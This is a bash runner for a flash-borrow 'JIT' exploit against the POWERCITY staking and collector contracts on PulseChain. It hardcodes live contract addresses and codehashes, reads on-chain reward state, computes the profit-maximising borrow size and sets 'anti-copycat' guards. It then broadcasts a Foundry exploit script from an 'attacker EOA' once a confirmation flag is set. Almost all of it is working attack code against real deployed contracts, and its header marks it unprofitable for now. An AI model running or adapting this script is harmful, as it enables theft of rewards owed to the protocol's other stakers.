#!/usr/bin/env bash
# EX-291 POWERCITY Core Protocol JIT collector rewards guarded runner.
# NO-GO at live state (pending $17.31 < break-even ~$298; 90% borrow net -$10.96).
# Safety: default is PREFLIGHT + DRY-RUN (forge script simulation, NO broadcast).
# Broadcast only with CONFIRM_BROADCAST=YES and all gates passing.
set -euo pipefail

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$DIR"

: "${RPC_URL:?set RPC_URL to a PulseChain (chain id 369) RPC endpoint}"
: "${PRIVATE_KEY:?set PRIVATE_KEY for the attacker EOA (never commit)}"

CHAIN_ID_EXPECTED=369
STAKER=0xa42BadB71271e9A460ED93C501308ECaab770c37
PAIR=0x956f097E055Fa16Aad35c339E17ACcbF42782DE6
HELPER=0xc66E6c80273de9596651CD953c0221FbaFA190Aa
LQTY_PLSX=0xd92DF13b6cd9eA8fc116b1865D2d72Be41d74B1a
LQTY_HEX=0xCeC2c718ceFdb3A515D3CC22e430b46933922CE4
COLL1=0xf7f49CfC7c7935bd4aaA22706213C7AAB52aC98C
DIST=0x6845ad29fd28c0783d1167e48f17762f91e1e489
EXPECTED_STAKER_KECCAK=0x57a83872fffb3835bed1b8b2d67e0c2985cc0439405b0f78be59f5f5ae61aa28
EXPECTED_PAIR_KECCAK=0x4d65271e337c3dbadc69a005b2aa77df8eb7025ab1b5ab3dddb13585b87f4aa5
EXPECTED_HELPER_KECCAK=0x2c87fd574d3700e2ac3a1f3bc8bf04e8d836c7b5b609e7e56c0eaeefbafa7808
MIN_PROFIT_USD="${MIN_PROFIT_USD:-5}"

echo "[1/8] chain-id check"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "$CHAIN_ID_EXPECTED" ]; then echo "ABORT: chain-id $CHAIN_ID != $CHAIN_ID_EXPECTED"; exit 1; fi

echo "[2/8] codehash checks (Staker / WATT-WPLS pair / CollectorHelper)"
for pair in "$STAKER:$EXPECTED_STAKER_KECCAK" "$PAIR:$EXPECTED_PAIR_KECCAK" "$HELPER:$EXPECTED_HELPER_KECCAK"; do
  addr="${pair%%:*}"; exp="${pair##*:}"
  got="$(cast keccak "$(cast code "$addr" --rpc-url "$RPC_URL")")"
  if [ "$got" != "$exp" ]; then echo "ABORT: codehash changed for $addr: $got != $exp"; exit 1; fi
done
echo "codehashes OK"

echo "[3/8] live state reads"
AMP_SUPPLY="$(cast call "$STAKER" 'ampSupply()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
AMP_SHARES="$(cast call "$STAKER" 'ampShares()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
WATT_RESERVE="$(cast call "$STAKER" 'wattReserve()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
RES="$(cast call "$PAIR" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL")"
R0="$(echo "$RES" | sed -n '1p' | awk '{print $1}')"
R1="$(echo "$RES" | sed -n '2p' | awk '{print $1}')"
PEND_PLSX="$(cast call "$LQTY_PLSX" 'getPendingETHGain(address)(uint256)' "$COLL1" --rpc-url "$RPC_URL" | awk '{print $1}')"
PEND_PXDC="$(cast call "$LQTY_PLSX" 'getPendingLUSDGain(address)(uint256)' "$COLL1" --rpc-url "$RPC_URL" | awk '{print $1}')"
PEND_HEX="$(cast call "$LQTY_HEX" 'getPendingETHGain(address)(uint256)' "$DIST" --rpc-url "$RPC_URL" | awk '{print $1}')"
PEND_HEXDC="$(cast call "$LQTY_HEX" 'getPendingLUSDGain(address)(uint256)' "$DIST" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "ampSupply=$AMP_SUPPLY ampShares=$AMP_SHARES wattReserve=$WATT_RESERVE"
echo "pair reserve WPLS=$R0 WATT=$R1"
echo "pending PLSX=$PEND_PLSX PXDC=$PEND_PXDC HEX=$PEND_HEX HEXDC=$PEND_HEXDC"

echo "[4/8] economics: compute pending USD, break-even and optimal borrow"
# Optional BORROW_WATT forces the borrow size; otherwise optimizer picks (B=0 if not profitable).
COMBINED="$(python3 - "$AMP_SUPPLY" "$AMP_SHARES" "$WATT_RESERVE" "$R0" "$R1" "$PEND_PLSX" "$PEND_PXDC" "$PEND_HEX" "$PEND_HEXDC" "${BORROW_WATT:-}" "${PLSX_PRICE_USD:-3.21019097890945e-6}" "${PXDC_PRICE_USD:-1.0963969669702}" "${HEX_PRICE_USD:-0.0011492916173299276}" "${HEXDC_PRICE_USD:-1.076056399615402}" "${WATT_PRICE_USD:-1.7553242330142436e-5}" <<'PY'
import sys, math
ampSupply=int(sys.argv[1]); ampShares=int(sys.argv[2]); wattReserve=int(sys.argv[3]); r0=int(sys.argv[4]); r1=int(sys.argv[5])
pend_plsx=int(sys.argv[6]); pend_pxdc=int(sys.argv[7]); pend_hex=int(sys.argv[8]); pend_hexdc=int(sys.argv[9])
forced=sys.argv[10]
p_plsx=float(sys.argv[11]); p_pxdc=float(sys.argv[12]); p_hex=float(sys.argv[13]); p_hexdc=float(sys.argv[14]); p_watt=float(sys.argv[15])
pending_usd=(pend_plsx/1e18)*p_plsx+(pend_pxdc/1e18)*p_pxdc+(pend_hex/1e8)*p_hex+(pend_hexdc/1e8)*p_hexdc
def amp_value(B): return max(math.isqrt(2*10**18*(B+wattReserve))-ampSupply,0)
def share(B):
    a=amp_value(B)
    return a/(ampShares+a) if a>0 else 0.0
def fee_watt(B): return (B*10000+9970)//9971-B
def net(B): return share(B)*pending_usd - fee_watt(B)/1e18*p_watt
if forced:
    B=int(forced); n=net(B); s=share(B); fw=fee_watt(B)
else:
    # optimizer
    best_n=0.0; best_B=0
    import numpy as np
    cands=set()
    for k in np.linspace(0,1,1001):
        cands.add(int((k**3)*r1)); cands.add(int(k*r1))
    for e in range(1,22): cands.add(min(10**e,r1-1))
    for B in cands:
        if B<=0 or B>=r1: continue
        n=net(B)
        if n>best_n: best_n=n; best_B=B
    B0=best_B
    for step in [10**12,10**10,10**8,10**6,10**4]:
        for k in range(-50,51):
            B=B0+k*step
            if B<=0 or B>=r1: continue
            n=net(B)
            if n>best_n: best_n=n; best_B=B
        B0=best_B
    B=best_B; n=best_n; s=share(B) if B>0 else 0.0; fw=fee_watt(B) if B>0 else 0
print(f"PENDING_USD={pending_usd:.6f}")
print(f"NET_USD={n:.6f}")
print(f"SHARE={s:.9f}")
print(f"BORROW_WATT={B}")
print(f"FEE_WATT={fw}")
print(f"PENDING_RAW {pend_plsx} {pend_pxdc} {pend_hex} {pend_hexdc}")
PY
)"
echo "$COMBINED" | sed -n '1,6p'
PENDING_USD="$(echo "$COMBINED" | sed -n 's/^PENDING_USD=//p')"
NET_USD="$(echo "$COMBINED" | sed -n 's/^NET_USD=//p')"
OPT_BORROW="$(echo "$COMBINED" | sed -n 's/^BORROW_WATT=//p')"
SHARE="$(echo "$COMBINED" | sed -n 's/^SHARE=//p')"
if python3 - "$NET_USD" "$MIN_PROFIT_USD" <<'PY'
import sys
sys.exit(0 if float(sys.argv[1]) < float(sys.argv[2]) else 1)
PY
then
  echo "ABORT: expected net \$$NET_USD < MIN_PROFIT_USD \$$MIN_PROFIT_USD (live NO-GO; set MIN_PROFIT_USD=-100 BORROW_WATT=227259075374623034205638176 MIN_REWARD_SCALE=0 only to inspect a simulation)"
  exit 1
fi
if [ "$OPT_BORROW" = "0" ] || [ -z "$OPT_BORROW" ]; then echo "ABORT: optimizer selected zero borrow (no profitable size)"; exit 1; fi
export BORROW_WATT="$OPT_BORROW"

echo "[5/8] build anti-copycat minimum reward guards (scale=${MIN_REWARD_SCALE:-0.9})"
SCALE="${MIN_REWARD_SCALE:-0.9}"
read -r MIN_PLSX MIN_PXDC MIN_HEX MIN_HEXDC <<<"$(python3 - "$COMBINED" "$SCALE" <<'PY'
import sys
lines=sys.argv[1].splitlines(); scale=float(sys.argv[2])
vals={}
for l in lines:
    if l.startswith('SHARE='): vals['s']=float(l.split('=')[1])
    if l.startswith('PENDING_RAW '):
        _,a,b,c,d=l.split(); vals['raw']=[int(a),int(b),int(c),int(d)]
s=vals.get('s',0.0); raw=vals.get('raw',[0,0,0,0])
print(int(raw[0]*s*scale),int(raw[1]*s*scale),int(raw[2]*s*scale),int(raw[3]*s*scale))
PY
)"
export MIN_PLSX MIN_PXDC MIN_HEX MIN_HEXDC
echo "MIN_PLSX=$MIN_PLSX MIN_PXDC=$MIN_PXDC MIN_HEX=$MIN_HEX MIN_HEXDC=$MIN_HEXDC (WPLS/LOAN/USDL/EARN/FLEX=0)"

echo "[6/8] broadcast confirmation gate"
if [ "${CONFIRM_BROADCAST:-NO}" != "YES" ]; then
  echo "DRY-RUN (default): forge script simulation only, no transactions broadcast."
  echo "PulseChain has no private mempool; submit via direct RPC/validator only after gates pass."
  forge script PulseJitExploit.s.sol:PulseJitScript --hardfork cancun -vvvv --rpc-url "$RPC_URL"
  exit 0
fi
if [ "${CONFIRM_BROADCAST:-NO}" = "YES" ] && [ "${MIN_PLSX:-0}" = "0" ] && [ "${MIN_PXDC:-0}" = "0" ] && [ "${MIN_HEX:-0}" = "0" ] && [ "${MIN_HEXDC:-0}" = "0" ]; then
  echo "ABORT: all min reward guards are zero; refusing broadcast"; exit 1
fi
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
PLS_BAL="$(cast balance "$SENDER" --rpc-url "$RPC_URL")"
echo "sender=$SENDER PLS balance=$PLS_BAL wei"
if python3 - "$PLS_BAL" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) > 0 else 1)
PY
then :; else echo "ABORT: sender has zero PLS for gas"; exit 1; fi

echo "[7/8] check sender fee WATT inventory (script transfers flash fee into attacker)"
FEE_WATT="$(echo "$COMBINED" | sed -n 's/^FEE_WATT=//p')"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
WATT_BAL="$(cast call 0xDfdc2836FD2E63Bba9f0eE07901aD465Bff4DE71 'balanceOf(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "sender=$SENDER WATT_balance=$WATT_BAL required_fee_watt=$FEE_WATT"
if [ "$CONFIRM_BROADCAST:-NO" = "YES" ] && python3 - "$WATT_BAL" "${FEE_WATT:-0}" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) < int(sys.argv[2]) else 1)
PY
then
  echo "ABORT: sender lacks fee WATT working capital ($WATT_BAL < $FEE_WATT); buy WATT on PulseX first (see REPORT §2)"; exit 1
fi

echo "[8/8] BROADCASTING (direct RPC; no private mempool on PulseChain)"
forge script PulseJitExploit.s.sol:PulseJitScript --hardfork cancun -vvvv --rpc-url "$RPC_URL" --broadcast
